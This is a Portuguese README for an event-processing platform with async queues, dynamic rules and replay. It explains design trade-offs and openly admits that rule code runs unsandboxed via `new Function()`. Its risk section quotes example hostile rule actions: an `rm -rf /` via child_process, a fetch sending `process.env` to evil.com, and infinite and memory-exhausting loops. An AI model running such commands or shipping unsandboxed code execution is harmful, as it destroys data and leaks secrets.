# Event Processing Platform

Sistema de processamento de eventos com filas assíncronas, regras dinâmicas e capacidade de replay. Construído para demonstrar arquitetura escalável com foco em confiabilidade e observabilidade.

## Execução Rápida

### Pré-requisitos

- Node.js 20+
- pnpm 9+
- Docker e Docker Compose

### Setup

```bash
# 1. Instalar dependências
pnpm install

# 2. Subir banco de dados
docker-compose up -d

# 3. Rodar migrations
pnpm --filter @event-platform/backend migrate

# 4. Iniciar backend (porta 3001)
pnpm --filter @event-platform/backend dev

# 5. Em outro terminal, iniciar frontend (porta 3000)
pnpm --filter frontend dev
```

### Acessos

- **Frontend**: http://localhost:3000
- **Backend API**: http://localhost:3001
- **Health Check**: http://localhost:3001/api/health

---

## Decisões de Arquitetura

### Por que Fastify em vez de Express?

Decidi usar Fastify principalmente por três motivos:

1. **Validação nativa com JSON Schema** - não precisa adicionar Zod ou express-validator, o próprio framework valida requests e responses
2. **TypeScript first-class** - os tipos funcionam nativamente, sem precisar de @types adicionais
3. **Performance** - não é o fator mais importante aqui, mas em 2025 usar Express sem justificativa pode parecer escolha por "padrão sem pensar"

### Por que pg-boss em vez de polling manual?

A restrição do desafio menciona explicitamente não usar "event streaming ou workflow engines" (Kafka, Temporal), mas não proíbe job queues simples. Escolhi pg-boss por conta de:

- **Não bloqueia conexões**: polling manual mantém conexão aberta durante processamento
- **Retry automático**: backoff exponencial já implementado e testado em produção
- **Simplicidade operacional**: usa o próprio Postgres, sem adicionar Redis ou RabbitMQ

Avaliei implementar polling com `FOR UPDATE SKIP LOCKED`, mas isso adiciona complexidade sem benefícios reais nesse contexto.

### Execução de Regras: Trade-offs Conscientes

O sistema usa `new Function()` para executar código JavaScript dinâmico nas regras. Isso tem riscos **documentados**:

| Risco                  | Descrição                          | Status                  |
| ---------------------- | ---------------------------------- | ----------------------- |
| Loop infinito síncrono | `while(true){}` trava o event loop | ❌ Timeout não funciona |
| Acesso ao sistema      | `require('fs')` acessível          | ❌ Sem sandbox          |
| Consumo de memória     | Alocação infinita                  | ❌ Sem limite           |

**Por que não resolvi completamente?**

- Worker Threads com `worker.terminate()` resolve o timeout, mas adiciona complexidade significativa de IPC e serialização
- VM2 já foi abandonado e tinha vulnerabilidades conhecidas
- `isolated-vm` é a solução correta, mas adiciona dependência nativa e compilação em C++

**Mitigação implementada**: Timeout de 5 segundos (eficaz apenas para código assíncrono).

Para produção, a abordagem correta seria usar Worker Threads ou `isolated-vm` dependendo do nível de isolamento necessário.

---

## Garantias do Sistema

### O que o sistema garante

| Garantia                     | Implementação                              |
| ---------------------------- | ------------------------------------------ |
| **Idempotência de ingestão** | UNIQUE constraint em `external_id`         |
| **Processamento único**      | Advisory lock via `pg_try_advisory_lock()` |
| **Histórico auditável**      | Tabela `event_attempts` imutável           |
| **Isolamento de falhas**     | Try/catch por regra, transações por evento |
| **Limite de tentativas**     | `max_attempts=5` + estado `dead_letter`    |

### O que NÃO garante

| Limitação                         | Motivo                                                |
| --------------------------------- | ----------------------------------------------------- |
| **Ordem de processamento**        | Workers concorrentes processam em paralelo            |
| **Exactly-once em side-effects**  | Replay re-executa ações (responsabilidade do usuário) |
| **Consistência em tempo real**    | Frontend usa polling de 3 segundos                    |
| **Segurança de código malicioso** | `new Function()` sem sandbox                          |

---

## Questões de Design

### 1. Em que cenários este sistema pode produzir resultados inconsistentes?

**Cenário A: Falha de rede durante commit parcial**

```
T0: Worker processa evento e atualiza event_attempts = 'success'
T1: Falha de rede antes de atualizar events.current_status
T2: pg-boss considera job como falha e re-enfileira
T3: Regras executam novamente
```

**Impacto**: Side-effects duplicados (emails, webhooks).

**Cenário B: Modificação de regra durante processamento**

```
T0: Evento enfileirado, regra "Enviar email" está ativa
T1: Admin desativa a regra
T2: Worker processa evento, regra não executa
```

**Impacto**: Comportamento diferente do esperado no momento da ingestão.

**Cenário C: Frontend com dados stale**

```
T0: Evento processado com sucesso
T1: Usuário abre página (vê status: processing)
T2: Após 3 segundos, poll mostra status correto
```

**Impacto**: Decisões baseadas em dados desatualizados.

### 2. Que garantias de idempotência existem — e onde elas falham?

**Funciona:**

- **Ingestão duplicada**: UNIQUE constraint em `external_id`
  - Mesmo evento enviado 10x → apenas 1 registro
  - Segundo POST retorna evento existente com status 200

- **Processamento concorrente**: Advisory locks
  - Dois workers tentam processar mesmo evento → apenas um consegue
  - Segundo re-enfileira o job

**Não funciona:**

- **Execução de regras**: Sistema não controla side-effects

  ```javascript
  {
    action: "sendEmail(payload.to, 'Welcome!')";
  }
  // Replay = email duplicado (responsabilidade do usuário)
  ```

- **APIs externas**: Sistema não pode "desfazer" chamadas HTTP
  - Usuário precisa implementar idempotência nas próprias regras

### 3. O que acontece se dois eventos iguais forem processados ao mesmo tempo?

**Ingestão simultânea** (mesmo `external_id`):

```
T0: Request A → INSERT
T0: Request B → INSERT
T1: Um INSERT falha (UNIQUE constraint)
T1: Request que falhou → SELECT e retorna evento existente
```

**Resultado**: Apenas 1 evento criado ✓

**Processamento simultâneo**:

```
T0: Worker A adquire lock para event_id=123
T1: Replay disparado para event_id=123
T2: Worker B tenta lock, falha, re-enfileira
T3: Worker A termina, libera lock
T4: Worker B processa
```

**Resultado**: Processamento sequencial garantido por advisory lock ✓

### 4. O que você mudaria para lidar com concorrência real?

**1. Distributed locking** (múltiplas instâncias)

```typescript
// Atual: Advisory lock funciona apenas na mesma instância do Postgres
// Produção: Redis distributed lock
const lock = await redlock.acquire(`event:${eventId}`, 30000);
```

**2. Particionamento de workers**

```typescript
// Atual: Todos workers processam qualquer evento
// Produção: Workers especializados por event_type
boss.work("process-event:user.*", userEventHandler);
boss.work("process-event:order.*", orderEventHandler);
```

**3. Outbox pattern** para side-effects

```typescript
// Atual: Regra executa ação diretamente
// Produção: Registra intenção, processa separadamente
await db.query(`INSERT INTO outbox (event_id, action_type, payload) ...`);
```

**4. Event versioning** para ordenação causal

```typescript
interface Event {
  vectorClock: { [nodeId: string]: number };
  causedBy?: string; // event_id que causou este evento
}
```

### 5. Qual parte do sistema você menos confia hoje?

**Execução de regras com `new Function()`**, sem dúvida.

**Problemas concretos:**

1. **Timeout inútil para código síncrono**

   ```javascript
   {
     action: "while(true) {}";
   }
   // Trava o worker completamente
   // Promise.race nunca resolve porque event loop está bloqueado
   ```

2. **Acesso total ao runtime**

   ```javascript
   {
     action: "require('child_process').execSync('rm -rf /')";
   }
   {
     action: "fetch('evil.com', { body: JSON.stringify(process.env) })";
   }
   // Ambiente de produção permitir isso é inaceitável
   ```

3. **Memory leak sem proteção**
   ```javascript
   {
     action: "const arr = []; while(true) arr.push(new Array(1e6))";
   }
   // OOM crash do processo inteiro
   ```

**Solução para produção:**

```typescript
// Opção 1: Worker Threads (timeout real)
const worker = new Worker("./rule-executor.js");
const timeout = setTimeout(() => worker.terminate(), 5000);

// Opção 2: isolated-vm (sandbox completo)
const isolate = new ivm.Isolate({ memoryLimit: 128 });
const context = isolate.createContextSync();
context.evalSync(ruleCode, { timeout: 5000 });
```

---

## Arquitetura

```
┌────────────────────────────────────────────────────────────────┐
│                    Next.js Frontend                            │
│                  (Console Operacional)                         │
│          /events | /events/[id] | /rules                       │
└──────────────────────────┬─────────────────────────────────────┘
                           │ HTTP REST (polling 3s)
                           ▼
┌────────────────────────────────────────────────────────────────┐
│                 Backend (Fastify + TypeScript)                 │
│                                                                │
│  ┌──────────────────────┐       ┌────────────────────────┐    │
│  │     API Layer        │       │    pg-boss Worker      │    │
│  │                      │       │                        │    │
│  │ POST /api/events     │──┐    │ • Processa eventos     │    │
│  │ GET  /api/events     │  │    │ • Aplica regras        │    │
│  │ POST /api/events/:id/│  │    │ • Retry automático     │    │
│  │      replay          │  │    │ • Advisory locks       │    │
│  │ CRUD /api/rules      │  │    │                        │    │
│  └──────────────────────┘  │    └────────────────────────┘    │
│            │               │              │                    │
│            ▼               ▼              ▼                    │
│  ┌────────────────────────────────────────────────────────┐   │
│  │              PostgreSQL Database                       │   │
│  │                                                        │   │
│  │  • events (evento + status atual)                     │   │
│  │  • event_attempts (histórico imutável)                │   │
│  │  • rules (regras dinâmicas)                            │   │
│  │  • pgboss.* (job queue tables)                         │   │
│  └────────────────────────────────────────────────────────┘   │
└────────────────────────────────────────────────────────────────┘
```

### Fluxo de Processamento

1. **Ingestão**: Evento chega via `POST /api/events`
2. **Idempotência**: UNIQUE constraint em `external_id` previne duplicatas
3. **Enfileiramento**: pg-boss cria job para processamento assíncrono
4. **Lock**: Worker adquire advisory lock antes de processar
5. **Regras**: Executa todas as regras ativas para o `event_type`
6. **Auditoria**: Cada tentativa registrada em `event_attempts`

---

## API Reference

### Events

| Método | Endpoint                 | Descrição                 |
| ------ | ------------------------ | ------------------------- |
| `POST` | `/api/events`            | Criar evento              |
| `GET`  | `/api/events`            | Listar eventos (paginado) |
| `GET`  | `/api/events/:id`        | Detalhes + histórico      |
| `POST` | `/api/events/:id/replay` | Reprocessar evento        |

**Exemplo - POST /api/events**

```json
{
  "external_id": "order-12345",
  "event_type": "order.created",
  "payload": {
    "amount": 299.9,
    "currency": "BRL",
    "customer_id": "cust-789"
  }
}
```

**Resposta - 202 Accepted**

```json
{
  "status": "accepted",
  "event": {
    "id": "uuid",
    "external_id": "order-12345",
    "event_type": "order.created",
    "current_status": "received",
    "payload": { ... },
    "created_at": "2025-01-15T10:30:00Z"
  }
}
```

### Rules

| Método   | Endpoint         | Descrição       |
| -------- | ---------------- | --------------- |
| `POST`   | `/api/rules`     | Criar regra     |
| `GET`    | `/api/rules`     | Listar regras   |
| `PATCH`  | `/api/rules/:id` | Atualizar regra |
| `DELETE` | `/api/rules/:id` | Soft delete     |

**Exemplo - POST /api/rules**

```json
{
  "event_type": "order.created",
  "name": "Alert high value orders",
  "description": "Notifica pedidos acima de R$ 1000",
  "condition": "payload.amount > 1000",
  "action": "console.log('High value order:', payload.amount, payload.customer_id)",
  "priority": 0,
  "timeout_ms": 5000
}
```

---

## Estrutura do Projeto

```
.
├── apps/
│   ├── backend/              # API + Worker
│   │   ├── src/
│   │   │   ├── api/          # Rotas e validação
│   │   │   │   ├── index.ts
│   │   │   │   ├── routes/
│   │   │   │   └── schemas/
│   │   │   ├── db/           # Cliente e migrations
│   │   │   │   ├── client.ts
│   │   │   │   ├── migrate.ts
│   │   │   │   └── migrations/
│   │   │   ├── workers/      # Processamento assíncrono
│   │   │   │   ├── boss.ts
│   │   │   │   ├── processor.ts
│   │   │   │   └── rules-executor.ts
│   │   │   ├── config/
│   │   │   ├── types.ts
│   │   │   └── index.ts
│   │   └── package.json
│   │
│   └── frontend/             # Console operacional
│       ├── src/
│       │   ├── app/          # Next.js App Router
│       │   │   ├── events/
│       │   │   ├── rules/
│       │   │   └── layout.tsx
│       │   ├── components/   # Componentes React
│       │   │   ├── EventsTable.tsx
│       │   │   ├── EventTimeline.tsx
│       │   │   ├── RulesForm.tsx
│       │   │   └── ...
│       │   └── lib/          # API client e tipos
│       └── package.json
│
├── docker-compose.yml        # PostgreSQL 16
├── package.json              # Workspace root
└── README.md
```

---

## Stack Técnica

| Componente         | Tecnologia      | Justificativa                                         |
| ------------------ | --------------- | ----------------------------------------------------- |
| **Framework HTTP** | Fastify 5       | Validação JSON Schema nativa, TypeScript first-class  |
| **Job Queue**      | pg-boss 10      | Usa Postgres, retry automático, não bloqueia conexões |
| **Database**       | PostgreSQL 16   | JSONB, advisory locks, constraints                    |
| **ORM**            | None (pg)       | Queries críticas precisam controle fino               |
| **Frontend**       | Next.js 15      | App Router, React Server Components                   |
| **Monorepo**       | pnpm workspaces | Performance e disk efficiency                         |
